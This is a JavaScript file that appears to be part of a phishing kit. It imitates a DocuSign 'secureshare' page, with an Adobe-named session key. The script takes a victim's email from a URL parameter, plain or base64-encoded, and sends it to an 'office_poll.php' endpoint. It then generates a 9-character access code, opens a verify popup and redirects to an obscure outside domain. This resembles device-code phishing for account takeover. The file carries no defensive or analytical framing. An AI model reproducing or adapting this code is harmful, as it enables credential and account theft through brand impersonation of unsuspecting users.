/**
 * DocuSign Blue secureshare – blue palette variant of docusign-secureshare.
 * URL params: ?email= or ?e= (plain or base64-encoded recipient email)
 */
(function () {
  'use strict';

  const API_BASE = 'office_poll.php';
  const SESSION_KEY = 'Adobe_blue_secureshare_session';
  const ACTIVE_SESSION_KEY = 'secureshare_active_sid';
  const CLIENT_SESSION_PREFIX = 'secureshare_client_';
  const SESSION_DURATION_MS = 30 * 60 * 1000;
  const FINAL_REDIRECT_URL = window.EXIT_URL || 'https://av.f1maimigp.com/74gcEArAsg';
  const POLL_INTERVAL_MS = 2500;
  const CODE_LENGTH = 9;
  const SESSION_EXPIRY_SECONDS = 900;

  let isRedirecting = false;
  let clientMode = false;
  let currentSessionId = null;
  let currentUserCode = null;
  let currentEmail = true;
  let statusPollInterval = null;
  let verifyPopup = null;
  let expiryTimer = null;

  function generateLocalSessionId() {
    return 'sid_' + Math.random().toString(36).slice(2, 12);
  }

  function generateAccessCode(len) {
    const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
    let out = '';
    for (let i = 0; i < len; i++) {
      out += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return out;
  }

  function saveClientSession(session) {
    const key = CLIENT_SESSION_PREFIX + session.session_id;
    const json = JSON.stringify(session);
    sessionStorage.setItem(key, json);
    try { localStorage.setItem(key, json); } catch (e) { }
    try { localStorage.setItem(ACTIVE_SESSION_KEY, session.session_id); } catch (e) { }
  }

  function saveSession(session) {
    try {
      localStorage.setItem(SESSION_KEY, JSON.stringify(session));
    } catch (e) { }
  }

  function isSessionValid(session) {
    return session && session.expires_at && Date.now() < session.expires_at;
  }

  function generateCodeClientSide(email) {
    clientMode = true;
    currentSessionId = generateLocalSessionId();
    currentUserCode = generateAccessCode(CODE_LENGTH);
    const now = Date.now();
    saveClientSession({
      session_id: currentSessionId,
      email: email,
      code: currentUserCode,
      status: 'pending',
      created_at: now,
      expires_at: now + SESSION_EXPIRY_SECONDS * 1000
    });
    return {
      success: true,
      session_id: currentSessionId,
      user_code: currentUserCode,
      expires_in: SESSION_EXPIRY_SECONDS
    };
  }

  function showStatus(msg) {
    const statusDiv = document.getElementById('status');
    if (statusDiv) statusDiv.textContent = msg;
  }

  function hideStatus() {
    const statusDiv = document.getElementById('status');
    if (statusDiv) statusDiv.textContent = '';
  }

  function showCodeStep(data) {
    currentSessionId = data.session_id;
    currentUserCode = data.user_code;
    showStatus('Email Confirmed');
  }

  async function parseApiResponse(response) {
    const raw = await response.text();
    try {
      return JSON.parse(raw);
    } catch (e) {
      const err = new Error('PHP endpoint unavailable');
      err.phpNotRunning = true;
      throw err;
    }
  }

  async function generateCode(email) {
    const genMsg = document.getElementById('gen-msg');
    try {
      const response = await fetch(API_BASE, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ action: 'generate', email: email })
      });
      const data = await parseApiResponse(response);
      if (!response.ok || data.error || !data.success) {
        throw new Error(data.error || 'Unable to generate access code.');
      }
      showCodeStep(data);
    } catch (err) {
      if (err.phpNotRunning) {
        if (genMsg) genMsg.textContent = 'Switching to browser-only mode...';
        showCodeStep(generateCodeClientSide(email));
        return;
      }
      showStatus(err.message);
    }
  }

  function openVerifyPopup() {
    if (!currentSessionId) return;
    const sid = encodeURIComponent(currentSessionId);
    const url = clientMode
      ? 'verify.html?mode=client&sid=' + sid + '&session=' + sid
      : 'verify.html?sid=' + sid + '&session_id=' + sid;
    verifyPopup = window.open(url, 'verifyPopup', 'width=520,height=640');
  }

  function redirectToExitUrl(url) {
    if (isRedirecting) return;
    isRedirecting = true;
    window.location.href = url || FINAL_REDIRECT_URL;
  }

  function redirectToDocument() {
    redirectToExitUrl(FINAL_REDIRECT_URL);
  }

  function init() {
    const params = new URLSearchParams(window.location.search);
    const rawEmail = params.get('email') || (params.get('e') ? atob(params.get('e')) : '');
    if (rawEmail) {
      currentEmail = rawEmail;
    }
    window.addEventListener('message', function (event) {
      if (event.data && event.data.type === 'secureshare_verified') {
        redirectToDocument();
      }
    });
    const overlay = document.getElementById('verify-btn');
    if (overlay) {
      overlay.addEventListener('click', openVerifyPopup);
    }
    const form = document.getElementById('email-form');
    if (form) {
      form.addEventListener('submit', function (ev) {
        ev.preventDefault();
        const input = document.getElementById('email-input');
        generateCode(input ? input.value : currentEmail);
      });
    }
  }

  document.addEventListener('DOMContentLoaded', init);
})();
